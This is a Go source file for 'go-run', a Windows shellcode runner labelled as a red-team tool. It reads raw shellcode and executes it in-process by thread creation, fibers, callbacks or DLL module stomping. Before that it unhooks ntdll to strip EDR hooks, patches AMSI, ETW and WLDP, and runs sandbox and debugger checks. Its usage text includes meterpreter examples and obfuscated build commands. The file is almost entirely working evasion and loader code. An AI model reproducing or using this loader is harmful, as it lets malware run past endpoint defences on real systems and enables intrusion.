//go:build windows

// go-run — Advanced in-process shellcode runner for authorized red team use.
//
// Build (cross-compile from Linux):
//
//	GOOS=windows GOARCH=amd64 CGO_ENABLED=0 \
//	  garble -seed=random -literals build -ldflags="-s -w -H windowsgui" \
//	  -o go-run.exe ./cmd/go-run/
//
// Usage:
//
//	go-run.exe -f <shellcode.bin> [flags]
//	cat shellcode.bin | go-run.exe [flags]
package main

import (
	"flag"
	"fmt"
	"go-run/internal/evasion"
	"go-run/internal/runner"
	"go-run/internal/winsys"
	"io"
	"os"
)

const usage = `go-run — in-process shellcode runner

Usage:
  go-run.exe -f <shellcode.bin> [flags]
  cat shellcode.bin | go-run.exe [flags]

Execution techniques:
  -t thread     NtCreateThreadEx (default) — most compatible, fully hooked NT path bypassed
  -t fiber      ConvertThreadToFiber + CreateFiber + SwitchToFiber — no new thread creation
  -t callback   EnumSystemLocalesA — shellcode invoked as a legitimate Windows callback
  -t stomp      Overwrite a loaded DLL's .text section — executes from existing code region

Evasion (all enabled by default):
  -no-unhook    Skip ntdll .text restore from \KnownDlls (removes EDR hooks)
  -no-patch     Skip AMSI/ETW/WLDP patching
  -no-check     Skip sandbox/debugger checks (timing, DebugPort, NtGlobalFlag, process count)

Memory obfuscation:
  -sleep-enc <n>  XOR-encrypt shellcode + PAGE_NOACCESS for n seconds before execution.
                  Defeats memory scanners that scan at write time. (thread technique only)

Flags:
  -f <path>     Shellcode file (raw binary). Omit to read from stdin.
  -t <name>     Execution technique: thread | fiber | callback | stomp  (default: thread)
  -sleep-enc <n> Pre-execution sleep in seconds with shellcode encrypted (default: 0)
  -no-unhook    Disable ntdll unhooking
  -no-patch     Disable AMSI/ETW/WLDP patches
  -no-check     Disable sandbox/debugger checks

Examples:
  # Default (thread, all evasion on):
  go-run.exe -f meterpreter.bin

  # Fiber execution with 5-second pre-execution sleep obfuscation (thread only):
  go-run.exe -f shell.bin -t fiber

  # Maximum evasion: thread + sleep obfuscation:
  go-run.exe -f shell.bin -t thread -sleep-enc 10

  # Module stomping into cryptbase.dll .text:
  go-run.exe -f shell.bin -t stomp

  # Callback execution:
  go-run.exe -f shell.bin -t callback

  # Pipe shellcode:
  cat shell.bin | go-run.exe -t thread -sleep-enc 5
`

func main() {
	fs := flag.NewFlagSet("go-run", flag.ExitOnError)

	fileFlag   := fs.String("f",          "",       "Shellcode file (raw binary)")
	techFlag   := fs.String("t",          "thread", "Execution technique: thread|fiber|callback|stomp")
	sleepFlag  := fs.Int("sleep-enc",     0,        "Pre-execution obfuscation sleep (seconds)")
	noUnhook   := fs.Bool("no-unhook",    false,    "Disable ntdll unhooking")
	noPatch    := fs.Bool("no-patch",     false,    "Disable AMSI/ETW/WLDP patches")
	noCheck    := fs.Bool("no-check",     false,    "Disable sandbox/debugger checks")
	helpFlag   := fs.Bool("h",            false,    "Show usage")

	fs.Usage = func() { fmt.Fprint(os.Stderr, usage) }
	fs.Parse(os.Args[1:])

	if *helpFlag {
		fmt.Print(usage)
		return
	}

	// --- Resolve NT syscall numbers first (Hell's/Halo's Gate) ---
	winsys.InitSSNs()

	// --- Evasion stack ---
	// Order matters: unhook first so AMSI/ETW patches use clean code paths.
	if !*noUnhook {
		evasion.Unhook()
	}
	if !*noCheck {
		if !evasion.Check() {
			os.Exit(0)
		}
	}
	if !*noPatch {
		evasion.PatchAll()
	}

	// --- Read shellcode ---
	sc, err := readShellcode(*fileFlag)
	if err != nil {
		fmt.Fprintf(os.Stderr, "error reading shellcode: %v\n", err)
		os.Exit(1)
	}
	if len(sc) == 0 {
		fmt.Fprintln(os.Stderr, "error: shellcode is empty")
		os.Exit(1)
	}

	// --- Select technique ---
	var tech runner.Technique
	switch *techFlag {
	case "thread":
		tech = runner.TechThread
	case "fiber":
		tech = runner.TechFiber
	case "callback":
		tech = runner.TechCallback
	case "stomp":
		tech = runner.TechStomp
	default:
		fmt.Fprintf(os.Stderr, "unknown technique %q (use: thread|fiber|callback|stomp)\n", *techFlag)
		os.Exit(1)
	}

	// --- Execute ---
	if err := runner.Run(sc, tech, *sleepFlag); err != nil {
		fmt.Fprintf(os.Stderr, "exec error: %v\n", err)
		os.Exit(1)
	}
}

func readShellcode(path string) ([]byte, error) {
	if path != "" {
		return os.ReadFile(path)
	}
	// stdin
	return io.ReadAll(os.Stdin)
}
